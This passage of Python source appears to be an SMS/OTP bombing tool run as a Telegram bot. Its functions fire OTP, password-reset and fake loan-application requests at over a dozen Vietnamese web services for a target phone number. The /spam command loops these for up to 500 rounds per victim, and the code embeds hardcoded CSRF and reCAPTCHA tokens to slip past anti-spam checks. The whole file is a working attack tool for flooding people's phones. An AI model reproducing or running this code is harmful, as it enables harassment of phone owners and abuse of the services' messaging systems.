        session.post("https://v2sslapimocha35.mocha.com.vn/ReengBackendBiz/genotp/v32", data=payload, timeout=5)
    except:
        pass

def send_otp_via_Bibabo(phone: str):
    try:
        session = get_session()
        params = {
            'phone': phone,
            'reCaptchaToken': "undefined",
            'appId': "7",
            'version': "2"
        }
        session.get("https://one.bibabo.vn/api/v1/login/otp/createOtp", params=params, timeout=5)
    except:
        pass

def send_otp_via_MOCA(phone: str):
    try:
        session = get_session()
        params = {'phoneNumber': phone}
        session.get("https://moca.vn/moca/v2/users/role", params=params, timeout=5)
    except:
        pass

def send_otp_via_pantio(phone: str):
    try:
        session = get_session()
        params = {'domain': 'pantiofashion.myharavan.com'}
        data = {'phoneNumber': phone}
        session.post('https://api.suplo.vn/v1/auth/customer/otp/sms/generate', params=params, data=data, timeout=5)
    except:
        pass

def send_otp_via_Routine(phone: str):
    try:
        session = get_session()
        data = {
            'telephone': phone,
            'isForgotPassword': '0',
        }
        session.post('https://routine.vn/customer/otp/send/', data=data, timeout=5)
    except:
        pass

def send_otp_via_vayvnd(phone: str):
    try:
        session = get_session()
        json_data_3 = {
            'login': phone,
            'trackingId': 'Kqoeash6OaH5e7nZHEBdTjrpAM4IiV4V9F8DldL6sByr7wKEIyAkjNoJ2d5sJ6i2',
            'antispamCheckData': {
                'hostname': 'vayvnd.vn',
                'recaptchaResponse': '03AFcWeA4a3of5F2rQflfDDN3PoKGexeshUPBijwHLLt_g5MKfy8DOVF7AtAdhNcRg0tk8OxQFZMluITyXgxDF56auNDfD2IqOBzc_0YEQKhjz28R_3Cv7da1x3t73L6y1uGHmh_vbGE4nwjMo6uqQD_4XaGXbrjK3A_MECVrnlxqSzdcFHT_dWY8dZY_XZrVZD8qAaRrxewtpoGroniGyrMXDQBqvpO8cv5NHF6HzebGbHr9pcFdjurawUgyfpvJaIf818dt0Fl71g6BYQ2PDWk81ZI7m6Zz2sIcb_RINTz4VPgnKHO2EYvhnMkxdVHf5H2u5sV1eJuQ-Ess3AgShIQXTbUhorpjz9CDlnKfwcMtQmV47LB_wrJIhkGAyjO2s4Uadi_DJaoqQuk5KzpgWbG0v7hVWoL_FtCxdRioMgrj4zMMGHGUGjsaHUw5f1FJ5ehwPX3BbfFDxgv6G-LAhPOJ6D7QtWP_2K-1Di2Y-DMBiM15k4sr9-jQq7Hb6i44Df3m0Pe4sF8w4DD6rCrj7qMhQFhz-FxTCMyKg1AZttUoWVYEpkuEudROLWWBoATDsLwdO1ICLaEGeA9V0dRfcFYNm1bpF8AC7Iuya-df_55Uvb3UP1bGDNEvkTPXZIN8gFosYfWFTOt6JbTdWBM11vNT1YzC9rAIsrgCG3FShXF_6dy7_uxJ9v2gykpQ6bHe9EMJEK9xsQn50kOTTXOLJPXxOdplk4LdQfVzgkWsMnGPhbtK5n5E8hFHz--vQy61eAHHJ0gxs1ybOgFpEn53BDkKWXyOrOvvEDDdffBhwwDcl1C5zKRN1-_gYLfgEMI8Hxmq7AWfF_kQ6eOPq2DM5JY01v4nuLj06s-RQwyKO_R1q6IS5LvWek425nDxjt7ihJLbfUotuMCWDvnBm_pSm05pTm8WL6twt9vLd_K4BB-ME-5DFAHbmopkZj6rGQhXGLMWEU-rvgOG-qgZ1_VE_0-j254Sw19qZcz_bdUGXxeblMoWThlaMf8OQT5s9O1enSYTPWCtMhWsgDT5Crb2xMGHWkO5nbC0X2KOT-uNWNIMldpA3DSs4jTSecEhZW2NPAjygBqSs4ZsllUOl8gaq5hv352ysq6T6nFs_fpoBhCNnhNQR0_G3Qw80ZS7cfC1YlCoDAItOd9AgD0oWsvjV9gUkSz9WgmkCL0vxnndR2ixnyolsRZqMxT7Q8RirZZU-plNUDW0Tj7cfkGPib4MFZ5P3J08LPP1uSeuctw4HXSRheltiEvu5IFZ4UExasH5yMbyTBYSrAMw9IlO3s8KnNu9UQMX9pOzjo8wXdS4QiSoOo0PjQ4RV881eL6ojJv-py9IVmezFvPohm9JmcFRgzuXWnv5WpXyclW1AhTHjGc19emxXc92q2fnqouvYr3-cgQtFyHJInovng8kmUBa-d8mSuT-36a6LaiqKLi-cw0sCVXHmOdXnULf7DMh48AD6VLDw49jwYeczc3K3WJDz0cWJDPZwen8GmC-uuhIGi1hER1q6Mfq01GCKs2lLwbmCysD9xURNFGXu9NUjHoE0J6QHlxdq95scnOone1SIivS0Y9OlK192g_C_c26g-7-aMft1_QQ4pb7r7asb-yHglSBAdL3DMHk4ig2qMf5bMX2Z01GDbt6pAC0UIjtsuSI0zwNQiyWV6rePlXp9_5n0VZD2svaUel7KnIv6SFyrwo2kk1Y1iaahtbk6rIWYW-oYcU4Xo67PzkSkd5o2BdVbMNoqyoE3_64SdGbCJhpMixqxBJTKVqeKn0ohM1H7m8RDs-ECaAfEHO8j96z1E1P2m0HVO5zJNB-8WnIEW3gJ1X5OjymNfqrMNr94626PA04O9_-NPTwuKFmIJZE2aEtItXRBvXR1GUZBdpH32PrECRp8Mo-sOz1W7UBwkvAfaOvYDn3zJ-k54emVQ4bf-vEpvDLYKtffIHmy1dcSMP8vhJJgykim-fxJ8cEYYKpRxWrE9CiobKH78pDTEIWIj8GzCkxrqbe4ycj5kA',
            },
        }
        session.post('https://api.vayvnd.vn/v2/users/password-reset', json=json_data_3, timeout=5)
    except:
        pass

def send_otp_via_tima(phone: str):
    try:
        session = get_session()
        data = {
            'application_full_name': 'Nguyen Van A',
            'application_mobile_phone': phone,
            'CityId': '1',
            'DistrictId': '16',
            'rules': 'true',
            'TypeTime': '1',
            'application_amount': '0',
            'application_term': '0',
            'UsertAgent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0',
            'IsApply': '1',
            'ProvinceName': 'ThÃ&nbsp;nh phá»‘ HÃ&nbsp; Ná»™i',
            'DistrictName': 'Huyá»‡n SÃ³c SÆ¡n',
            'product_id': '2',
        }
        session.post('https://tima.vn/Borrower/RegisterLoanCreditFast', data=data, timeout=5)
    except:
        pass

def send_otp_via_moneygo(phone: str):
    try:
        session = get_session()
        data = {
            '_token': 'X7pFLFlcnTEmsfjHE5kcPA1KQyhxf6qqL6uYtWCV',
            'total': '56688000',
            'phone': phone,
            'agree': '1',
        }
        session.post('https://moneygo.vn/dang-ki-vay-nhanh', data=data, timeout=5)
    except:
        pass

def send_otp_via_pico(phone: str):
    try:
        session = get_session()
        json_data_2 = {'phone': phone}
        session.post('https://auth.pico.vn/user/api/auth/login/request-otp', json=json_data_2, timeout=5)
    except:
        pass

def send_otp_via_PNJ(phone: str):
    try:
        session = get_session()
        data = {
            '_method': 'POST',
            '_token': '0BBfISeNy2M92gosYZryQ5KbswIDry4KRjeLwvhU',
            'type': 'zns',
            'phone': phone,
        }
        session.post('https://www.pnj.com.vn/customer/otp/request', data=data, timeout=5)
    except:
        pass

def send_otp_via_TINIWORLD(phone: str):
    try:
        session = get_session()
        data = {
            '_csrf': '',
            'clientId': '609168b9f8d5275ea1e262d6',
            'redirectUrl': 'https://tiniworld.com',
            'phone': phone,
        }
        session.post('https://prod-tini-id.nkidworks.com/auth/tinizen', data=data, timeout=5)
    except:
        pass

def send_otp_via_takomo(phone: str):
    try:
        session = get_session()
        json_data = {"data": {"phone": phone, "code": "resend", "channel": "ivr"}}
        session.post('https://lk.takomo.vn/api/4/client/otp/send', json=json_data, timeout=5)
    except:
        pass

def send_otp_via_paynet(phone: str):
    try:
        session = get_session()
        data = {
            'MobileNumber': phone,
            'IsForget': 'N',
        }
        session.post('https://merchant.paynetone.vn/User/GetOTP', data=data, verify=False, timeout=5)
    except:
        pass

# CÁC LỆNH TELEGRAM (giữ nguyên)
@bot.message_handler(commands=['start', 'help'])
def cmd_start(message: Message):
    bot.reply_to(message, "Lenh:\n/spam <so> <so vong>\n/stop <so> hoac /stopall\n/status")

@bot.message_handler(commands=['spam'])
def cmd_spam(message: Message):
    parts = message.text.split()
    if len(parts) != 3:
        bot.reply_to(message, "Dung: /spam 0909123456 30")
        return

    phone = parts[1].strip()
    try:
        count = int(parts[2])
    except:
        bot.reply_to(message, "So vong phai la so nguyen.")
        return

    if count < 1 or count > 500:
        bot.reply_to(message, "So vong: 1-500")
        return

    if not is_valid_vn_phone(phone):
        bot.reply_to(message, "So khong hop le (03/05/07/08/09 + 8 so)")
        return

    with jobs_lock:
        if phone in active_jobs:
            bot.reply_to(message, f"{phone} dang chay. Dung /stop {phone}")
            return
        if len(active_jobs) >= MAX_CONCURRENT_TARGETS:
            bot.reply_to(message, f"Dat gioi han {MAX_CONCURRENT_TARGETS} job.")
            return

        stop_event = threading.Event()
        job_thread = threading.Thread(target=spam_worker, args=(phone, count, stop_event), daemon=True)

        active_jobs[phone] = {
            'stop_event': stop_event,
            'thread': job_thread,
            'rounds': count,
            'started': datetime.now(),
            'chat_id': message.chat.id
        }
        job_thread.start()

    bot.reply_to(message, f"Bat dau spam {phone} ({count} vong). Dung /stop {phone} de dung.")

@bot.message_handler(commands=['stop'])
def cmd_stop(message: Message):
    parts = message.text.split()
    target = parts[1].strip() if len(parts) > 1 else None

    with jobs_lock:
        if target:
            if target not in active_jobs:
                bot.reply_to(message, f"Khong tim thay {target}")
                return
            active_jobs[target]['stop_event'].set()
            bot.reply_to(message, f"Da yeu cau dung {target}...")
        else:
            if not active_jobs:
                bot.reply_to(message, "Khong co job nao dang chay.")
                return
            lines = ["Job dang chay:"]
            for ph, info in active_jobs.items():
                elapsed = (datetime.now() - info['started']).seconds // 60
                lines.append(f"- {ph} ({info['rounds']} vong) - {elapsed} phut")
            bot.reply_to(message, "\n".join(lines))

@bot.message_handler(commands=['stopall'])
def cmd_stopall(message: Message):
    with jobs_lock:
        cnt = len(active_jobs)
        if cnt == 0:
            bot.reply_to(message, "Khong co job nao.")
            return
        for info in active_jobs.values():
            info['stop_event'].set()
        bot.reply_to(message, f"Da yeu cau dung tat ca ({cnt} job).")

@bot.message_handler(commands=['status'])
def cmd_status(message: Message):
    with jobs_lock:
        if not active_jobs:
            bot.reply_to(message, "Khong co job nao.")
            return
        lines = [f"Dang chay {len(active_jobs)}/{MAX_CONCURRENT_TARGETS} job:"]
        for ph, info in active_jobs.items():
            start_str = info['started'].strftime("%H:%M:%S")
            lines.append(f"- {ph} - {info['rounds']} vong - bat dau {start_str}")
        bot.reply_to(message, "\n".join(lines))

# FLASK + POLLING
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot dang chay (Optimized Version)"

def run_polling():
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as e:
            print(f"Polling error: {e}")
            time.sleep(10)

if __name__ == '__main__':
    threading.Thread(target=run_polling, daemon=True).start()
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)
